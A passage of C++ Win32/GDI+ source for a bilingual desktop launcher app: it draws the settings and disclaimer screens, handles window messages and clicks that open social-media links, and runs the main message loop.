        pen.SetLineCap(LineCapRound, LineCapRound, DashCapRound);
        g.DrawLine(&pen, bx1 + bw * 0.28f, by + bh * 0.5f, bx1 + bw * 0.72f, by + bh * 0.5f);
        g.DrawLine(&pen, bx2 + bw * 0.30f, by + bh * 0.30f, bx2 + bw * 0.70f, by + bh * 0.70f);
        g.DrawLine(&pen, bx2 + bw * 0.70f, by + bh * 0.30f, bx2 + bw * 0.30f, by + bh * 0.70f);
    }
}

void DrawSettings(Graphics& g) {
    const int w = g_w, h = g_h;
    const Theme& th = kThemes[g_theme];

    Fill(g, w, h, 20, 18, 34);

    FontFamily yh(L"Microsoft YaHei");
    Font fTitle(&yh, h * 0.040f, FontStyleBold, UnitPixel);
    Font fLabel(&yh, h * 0.020f, FontStyleBold, UnitPixel);
    Font fBody(&yh, h * 0.018f, FontStyleRegular, UnitPixel);
    Font fSmall(&yh, h * 0.015f, FontStyleRegular, UnitPixel);

    Txt(g, g_lang == 0 ? L"个性化设置" : L"Personalization", fTitle,
        Color(255, 250, 249, 252), w * 0.06f, h * 0.075f);

    Txt(g, g_lang == 0 ? L"主题色" : L"Accent color", fLabel,
        Color(230, 230, 228, 240), w * 0.06f, h * 0.19f);

    for (int i = 0; i < kThemeCount; ++i) {
        const float sz = h * 0.062f;
        const float x = w * 0.06f + i * (sz + w * 0.028f);
        const float y = h * 0.235f;

        g_themeRects[i] = RECT{ (LONG)x, (LONG)y, (LONG)(x + sz), (LONG)(y + sz) };
        SolidBrush b(kThemes[i].accent);
        g.FillEllipse(&b, x, y, sz, sz);
        if (i == g_theme) {
            Pen ring(Color(255, 255, 255, 255), 2.6f);
            g.DrawEllipse(&ring, x - 6, y - 6, sz + 12, sz + 12);
        }
        Txt(g, kThemes[i].name, fSmall, Color(220, 215, 213, 228),
            x + sz / 2, y + sz + h * 0.022f, StringAlignmentCenter);
    }

    Txt(g, g_lang == 0 ? L"语言" : L"Language", fLabel,
        Color(230, 230, 228, 240), w * 0.06f, h * 0.44f);
    {
        const float bw = w * 0.20f, bh = h * 0.062f;
        const float x = w * 0.06f, y = h * 0.485f;
        g_langRect = RECT{ (LONG)x, (LONG)y, (LONG)(x + bw), (LONG)(y + bh) };
        RoundRect(g, RectF(x, y, bw, bh), h * 0.012f, Color(200, 34, 30, 50));
        RoundRectStroke(g, RectF(x, y, bw, bh), h * 0.012f, th.accent, 1.4f);
        Txt(g, g_lang == 0 ? L"中文 / English" : L"English / 中文", fBody,
            Color(255, 240, 238, 250), x + bw / 2, y + bh * 0.5f, StringAlignmentCenter);
    }

    Txt(g, g_lang == 0 ? L"背景遮罩" : L"Backdrop dim", fLabel,
        Color(230, 230, 228, 240), w * 0.06f, h * 0.60f);
    {
        const float bw = w * 0.20f, bh = h * 0.062f;
        const float x = w * 0.06f, y = h * 0.645f;
        g_dimRect = RECT{ (LONG)x, (LONG)y, (LONG)(x + bw), (LONG)(y + bh) };
        RoundRect(g, RectF(x, y, bw, bh), h * 0.012f,
                  g_dim ? th.accent : Color(200, 34, 30, 50));
        Txt(g, g_dim ? (g_lang == 0 ? L"已开启" : L"On") : (g_lang == 0 ? L"已关闭" : L"Off"),
            fBody, g_dim ? Color(255, 26, 22, 12) : Color(220, 230, 228, 240),
            x + bw / 2, y + bh * 0.5f, StringAlignmentCenter);
    }

    {
        const float x = w * 0.52f, y = h * 0.19f;
        Txt(g, g_lang == 0 ? L"关于" : L"About", fLabel, Color(230, 230, 228, 240), x, y);

        const wchar_t* lines[] = {
            L"Mialow Launcher",
            L"版本 26.3",
            L"",
            L"启动项配置：launcher.ini（与 exe 同目录）",
            L"  [items]",
            L"  1=名称|类型|目标",
            L"  类型：url / exe / cmd / func",
            L"",
            L"未找到配置文件时使用内置列表",
        };
        float ly = y + h * 0.055f;
        for (const auto* s : lines) {
            Txt(g, s, fSmall, Color(215, 210, 208, 226), x, ly);
            ly += h * 0.040f;
        }
    }

    {
        const float bw = w * 0.15f, bh = h * 0.07f;
        const float x = w * 0.06f, y = h - bh - h * 0.075f;
        g_btnBack = RECT{ (LONG)x, (LONG)y, (LONG)(x + bw), (LONG)(y + bh) };

        RoundRect(g, RectF(x, y, bw, bh), h * 0.014f, th.accent);
        Txt(g, g_lang == 0 ? L"返回" : L"Back", fBody, Color(255, 26, 22, 12),
            x + bw / 2, y + bh * 0.5f, StringAlignmentCenter);
    }
}

void DrawDisclaimer(Graphics& g) {
    const int w = g_w, h = g_h;
    const DisclaimerText& d = kDisclaimer[g_discLang];

    if (g_bg && g_bg->GetLastStatus() == Ok) {
        const REAL iw = (REAL)g_bg->GetWidth(), ih = (REAL)g_bg->GetHeight();
        const REAL sc = std::max((REAL)w / iw, (REAL)h / ih);
        g.DrawImage(g_bg, RectF((w - iw * sc) / 2, (h - ih * sc) / 2, iw * sc, ih * sc));
    } else {
        Fill(g, w, h, 22, 20, 38);
    }
    SolidBrush veil(Color(210, 10, 8, 18));
    g.FillRectangle(&veil, RectF(0, 0, (REAL)w, (REAL)h));

    FontFamily yh(L"Microsoft YaHei");
    Font fTitle(&yh, h * 0.032f, FontStyleBold, UnitPixel);
    Font fIntro(&yh, h * 0.017f, FontStyleRegular, UnitPixel);
    Font fItem(&yh, h * 0.0165f, FontStyleRegular, UnitPixel);
    Font fTab(&yh, h * 0.015f, FontStyleRegular, UnitPixel);
    Font fBtn(&yh, h * 0.022f, FontStyleBold, UnitPixel);

    const float cw = w * 0.80f, ch = h * 0.82f;
    const float cx = (w - cw) / 2, cy = (h - ch) / 2;

    RoundRect(g, RectF(cx, cy, cw, ch), h * 0.016f, Color(248, 26, 22, 40));
    RoundRectStroke(g, RectF(cx, cy, cw, ch), h * 0.016f, Color(150, 220, 90, 80), 1.6f);

    TxtBox(g, d.title, fTitle, Color(255, 244, 120, 120),
           cx + cw * 0.06f, cy + ch * 0.060f, cw * 0.88f);

    TxtBox(g, d.intro, fIntro, Color(235, 226, 224, 238),
           cx + cw * 0.06f, cy + ch * 0.140f, cw * 0.88f);

    float y = cy + ch * 0.255f;
    for (int i = 0; i < 6; ++i) {
        TxtBox(g, d.items[i], fItem, Color(255, 246, 244, 250),
               cx + cw * 0.07f, y, cw * 0.86f);
        y += ch * 0.072f;
    }

    {
        const float tabW = cw * 0.135f, tabH = h * 0.040f;
        const float ty = cy + ch * 0.745f;
        float tx = cx + cw * 0.06f;

        for (int i = 0; i < kLangCount; ++i) {
            const RectF r(tx, ty, tabW, tabH);
            g_discTabs[i] = RECT{ (LONG)r.X, (LONG)r.Y, (LONG)(r.X + r.Width), (LONG)(r.Y + r.Height) };

            RoundRect(g, r, h * 0.007f,
                      i == g_discLang ? Color(255, 220, 90, 80) : Color(210, 40, 36, 56));
            Txt(g, kDisclaimer[i].tab, fTab,
                i == g_discLang ? Color(255, 255, 250, 250) : Color(220, 210, 206, 226),
                r.X + r.Width / 2, r.Y + r.Height * 0.48f, StringAlignmentCenter);

            tx += tabW + cw * 0.012f;
        }
    }

    {
        const float bw = cw * 0.19f, bh = h * 0.062f;
        const float by = cy + ch - bh - h * 0.040f;
        const float b1 = cx + cw - bw * 2 - cw * 0.045f;

        g_btnCancel = RECT{ (LONG)b1, (LONG)by, (LONG)(b1 + bw), (LONG)(by + bh) };
        g_btnAgree  = RECT{ (LONG)(b1 + bw + cw * 0.02f), (LONG)by,
                            (LONG)(b1 + bw * 2 + cw * 0.02f), (LONG)(by + bh) };

        RoundRect(g, RectF(b1, by, bw, bh), h * 0.012f, Color(210, 44, 40, 58));
        RoundRectStroke(g, RectF(b1, by, bw, bh), h * 0.012f, Color(110, 230, 226, 240), 1.2f);
        Txt(g, d.cancel, fBtn, Color(255, 235, 232, 244),
            b1 + bw / 2, by + bh * 0.48f, StringAlignmentCenter);

        RoundRect(g, RectF(b1 + bw + cw * 0.02f, by, bw, bh), h * 0.012f, Color(255, 200, 60, 56));
        Txt(g, d.agree, fBtn, Color(255, 255, 250, 250),
            b1 + bw + cw * 0.02f + bw / 2, by + bh * 0.48f, StringAlignmentCenter);
    }
}

void Paint(HWND hwnd) {
    PAINTSTRUCT ps;
    HDC hdc = BeginPaint(hwnd, &ps);

    RECT rc{};
    GetClientRect(hwnd, &rc);
    const int w = rc.right - rc.left, h = rc.bottom - rc.top;

    HDC mem = CreateCompatibleDC(hdc);
    HBITMAP bmp = CreateCompatibleBitmap(hdc, w, h);
    HGDIOBJ old = SelectObject(mem, bmp);

    {
        Graphics g(mem);
        g.SetSmoothingMode(SmoothingModeAntiAlias);
        g.SetTextRenderingHint(TextRenderingHintClearTypeGridFit);
        if (g_screen == SC_MAIN)            DrawMain(g, mem);
        else if (g_screen == SC_SETTINGS)   DrawSettings(g);
        else                                DrawDisclaimer(g);
    }

    BitBlt(hdc, 0, 0, w, h, mem, 0, 0, SRCCOPY);
    SelectObject(mem, old);
    DeleteObject(bmp);
    DeleteDC(mem);
    EndPaint(hwnd, &ps);
}

// ---------------------------------------------------------------------------
//  窗口过程
// ---------------------------------------------------------------------------
LRESULT CALLBACK Proc(HWND hwnd, UINT msg, WPARAM wp, LPARAM lp) {
    switch (msg) {
    case WM_PAINT:
        Paint(hwnd);
        return 0;

    case WM_NCHITTEST: {
        POINT pt{ GET_X_LPARAM(lp), GET_Y_LPARAM(lp) };
        ScreenToClient(hwnd, &pt);
        if (Hit(g_btnMin, pt.x, pt.y) || Hit(g_btnClose, pt.x, pt.y)) return HTCLIENT;
        if (pt.y < 46) return HTCAPTION;
        return HTCLIENT;
    }

    case WM_LBUTTONDOWN: {
        const int x = GET_X_LPARAM(lp), y = GET_Y_LPARAM(lp);

        if (Hit(g_btnClose, x, y)) { DestroyWindow(hwnd); return 0; }
        if (Hit(g_btnMin, x, y)) { ShowWindow(hwnd, SW_MINIMIZE); return 0; }

        if (g_screen == SC_MAIN) {
            if (Hit(g_circBili, x, y)) { ShellExecuteW(nullptr, L"open", kUrlBili, nullptr, nullptr, SW_SHOWNORMAL); return 0; }
            if (Hit(g_circKs, x, y))   { ShellExecuteW(nullptr, L"open", kUrlKs, nullptr, nullptr, SW_SHOWNORMAL); return 0; }
            if (Hit(g_circDy, x, y))   { ShellExecuteW(nullptr, L"open", kUrlDy, nullptr, nullptr, SW_SHOWNORMAL); return 0; }
            if (Hit(g_circGh, x, y))   { ShellExecuteW(nullptr, L"open", kUrlGh, nullptr, nullptr, SW_SHOWNORMAL); return 0; }

            if (Hit(g_btnGear, x, y)) { g_screen = SC_SETTINGS; InvalidateRect(hwnd, nullptr, FALSE); return 0; }

            for (int i = 0; i < kVersionCount; ++i) {
                if (Hit(g_tabRects[i], x, y)) {
                    g_activeVersion = i;
                    InvalidateRect(hwnd, nullptr, FALSE);
                    return 0;
                }
            }

            if (Hit(g_btnSite, x, y)) {
                ShellExecuteW(nullptr, L"open", kUrlBili, nullptr, nullptr, SW_SHOWNORMAL);
                return 0;
            }

            if (Hit(g_btnStart, x, y)) {
                g_screen = SC_DISCLAIMER;
                InvalidateRect(hwnd, nullptr, FALSE);
                return 0;
            }
        } else {
            for (int i = 0; i < kThemeCount; ++i) {
                if (Hit(g_themeRects[i], x, y)) { g_theme = i; InvalidateRect(hwnd, nullptr, FALSE); return 0; }
            }
            if (Hit(g_langRect, x, y)) { g_lang = (g_lang + 1) % 2; InvalidateRect(hwnd, nullptr, FALSE); return 0; }
            if (Hit(g_dimRect, x, y))  { g_dim = !g_dim; InvalidateRect(hwnd, nullptr, FALSE); return 0; }
            if (Hit(g_btnBack, x, y))  { g_screen = SC_MAIN; InvalidateRect(hwnd, nullptr, FALSE); return 0; }
        }

        if (g_screen == SC_DISCLAIMER) {
            for (int i = 0; i < kLangCount; ++i) {
                if (Hit(g_discTabs[i], x, y)) {
                    g_discLang = i;
                    InvalidateRect(hwnd, nullptr, FALSE);
                    return 0;
                }
            }
            if (Hit(g_btnCancel, x, y)) {
                g_screen = SC_MAIN;
                InvalidateRect(hwnd, nullptr, FALSE);
                return 0;
            }
            if (Hit(g_btnAgree, x, y)) {
                g_screen = SC_MAIN;
                InvalidateRect(hwnd, nullptr, FALSE);
                OnStart(hwnd);
                return 0;
            }
        }
        return 0;
    }

    case WM_SETCURSOR:
        if (LOWORD(lp) == HTCLIENT) {
            POINT pt{};
            GetCursorPos(&pt);
            ScreenToClient(hwnd, &pt);

            bool hand = false;
            if (g_screen == SC_MAIN) {
                hand = Hit(g_btnStart, pt.x, pt.y) || Hit(g_btnSite, pt.x, pt.y) ||
                       Hit(g_btnGear, pt.x, pt.y) ||
                       Hit(g_btnMin, pt.x, pt.y) || Hit(g_btnClose, pt.x, pt.y) ||
                       Hit(g_circBili, pt.x, pt.y) || Hit(g_circKs, pt.x, pt.y) ||
                       Hit(g_circDy, pt.x, pt.y) || Hit(g_circGh, pt.x, pt.y);
                for (int i = 0; i < kVersionCount && !hand; ++i) hand = Hit(g_tabRects[i], pt.x, pt.y);
            } else {
                hand = Hit(g_btnBack, pt.x, pt.y) || Hit(g_langRect, pt.x, pt.y) || Hit(g_dimRect, pt.x, pt.y);
                for (int i = 0; i < kThemeCount && !hand; ++i) hand = Hit(g_themeRects[i], pt.x, pt.y);
            }
            SetCursor(LoadCursorW(nullptr, hand ? IDC_HAND : IDC_ARROW));
            return TRUE;
        }
        break;

    case WM_DESTROY:
        PostQuitMessage(0);
        return 0;
    }
    return DefWindowProcW(hwnd, msg, wp, lp);
}

// ---------------------------------------------------------------------------
//  入口
// ---------------------------------------------------------------------------
int WINAPI wWinMain(HINSTANCE hInst, HINSTANCE, PWSTR, int) {
    SetProcessDPIAware();

    GdiplusStartupInput gsi;
    ULONG_PTR token = 0;
    if (GdiplusStartup(&token, &gsi, nullptr) != Ok) return 1;

    g_bg = LoadPngRes(2102);

    g_promo = LoadPngRes(2100);

    g_icon = (HICON)LoadImageW(hInst, MAKEINTRESOURCEW(1), IMAGE_ICON, 256, 256, LR_DEFAULTCOLOR);
    if (!g_icon) g_icon = LoadIconW(hInst, MAKEINTRESOURCEW(1));
    g_iconBmp = IconToBitmap(g_icon, 128);

    g_social[0] = LoadPngRes(2110);
    g_social[1] = LoadPngRes(2111);
    g_social[2] = LoadPngRes(2112);
    g_social[3] = LoadPngRes(2113);

    WNDCLASSEXW wc{};
    wc.cbSize = sizeof(wc);
    wc.lpfnWndProc = Proc;
    wc.hInstance = hInst;
    wc.hCursor = LoadCursorW(nullptr, IDC_ARROW);
    wc.lpszClassName = kClass;
    wc.hIcon = g_icon;
    RegisterClassExW(&wc);

    const int sw = GetSystemMetrics(SM_CXSCREEN);
    const int sh = GetSystemMetrics(SM_CYSCREEN);

    HWND hwnd = CreateWindowExW(0, kClass, kAppName,
                             WS_POPUP | WS_VISIBLE | WS_MINIMIZEBOX,
                             (sw - g_w) / 2, (sh - g_h) / 2, g_w, g_h,
                             nullptr, nullptr, hInst, nullptr);
    if (!hwnd) { GdiplusShutdown(token); return 1; }

    HRGN rgn = CreateRoundRectRgn(0, 0, g_w + 1, g_h + 1, 26, 26);
    SetWindowRgn(hwnd, rgn, TRUE);

    ShowWindow(hwnd, SW_SHOW);
    UpdateWindow(hwnd);

    MSG msg{};
    while (GetMessageW(&msg, nullptr, 0, 0) > 0) {
        TranslateMessage(&msg);
        DispatchMessageW(&msg);
    }

    delete g_bg;
    GdiplusShutdown(token);
    return 0;
}